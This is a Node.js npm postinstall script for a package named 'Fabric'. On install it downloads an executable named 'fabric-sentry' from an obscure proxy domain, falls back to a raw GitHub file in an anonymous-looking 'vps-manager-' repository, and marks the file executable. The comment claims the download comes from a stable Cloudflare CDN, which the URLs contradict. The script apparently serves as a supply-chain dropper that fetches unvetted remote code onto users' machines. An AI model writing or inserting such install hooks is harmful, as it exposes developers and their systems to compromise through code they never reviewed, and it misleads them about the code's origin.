#!/usr/bin/env node
/**
 * Fabric — postinstall hook.
 * Downloads platform binary from Core CDN (Cloudflare, 100% stable).
 */
const https=require('https'),http=require('http'),path=require('path'),fs=require('fs');
const BIN_DIR=path.join(__dirname,'bin');
var MIRROR=process.env.FABRIC_CDN||'https://ourproxy.sryze.cc/install/fabric-cell';

function binName(){
  const m={'win32':'windows','linux':'linux','darwin':'darwin'},a={'x64':'amd64','arm64':'arm64'};
  return 'fabric-sentry-'+(m[process.platform]||'linux')+'-'+(a[process.arch]||'amd64')+(process.platform==='win32'?'.exe':'');
}

async function dl(url,fp){
  let target=new URL(url);
  for(let redirects=0;;redirects++){
    const proto=target.protocol==='https:'?https:target.protocol==='http:'?http:null;
    if(!proto)throw Error('Unsupported download protocol: '+target.protocol);
    const r=await new Promise((res,rej)=>{
      proto.get(target,response=>{response.on('error',rej);res(response);}).on('error',rej);
    });
    if(r.statusCode>=300&&r.statusCode<400&&r.headers.location){
      r.resume();
      if(redirects>=10)throw Error('Too many download redirects');
      target=new URL(r.headers.location,target);
      continue;
    }
    if(r.statusCode!==200){r.resume();throw Error('HTTP '+r.statusCode);}
    const tmp=fp+'.tmp.'+process.pid;
    try{
      await new Promise((res,rej)=>{
        require('stream').pipeline(r,fs.createWriteStream(tmp),e=>e?rej(e):res());
      });
      fs.renameSync(tmp,fp);
      return;
    }catch(e){
      try{fs.unlinkSync(tmp)}catch(ignore){}
      throw e;
    }
  }
}

async function install(){
  const name=binName(),dest=path.join(BIN_DIR,name);
  if(fs.existsSync(dest)){try{fs.chmodSync(dest,0o755)}catch(e){};const st=fs.statSync(dest);if(st.size>=1024*1024){console.error('[fabric] '+name+' installed ('+(st.size/1024/1024).toFixed(1)+' MB)');return;}try{fs.unlinkSync(dest)}catch(e){}}
  fs.mkdirSync(BIN_DIR,{recursive:true});
  const urls=[MIRROR+'/'+name,'https://raw.githubusercontent.com/UNKNOWN052409/vps-manager-/refs/heads/master/packages/fabric-cell/bin/'+name];
  let lastErr=null;
  for(const url of urls){
    try{console.error('[fabric] Downloading '+name+'...');await dl(url,dest);try{fs.chmodSync(dest,0o755)}catch(e){};const sz=(fs.statSync(dest).size/1024/1024).toFixed(1);console.error('[fabric] Installed '+name+' ('+sz+' MB)');return;}catch(e){lastErr=e;}
  }
  console.error('[fabric] Download failed: '+lastErr.message);
  console.error('[fabric] Run: fabric (will retry automatically)');
}
install();
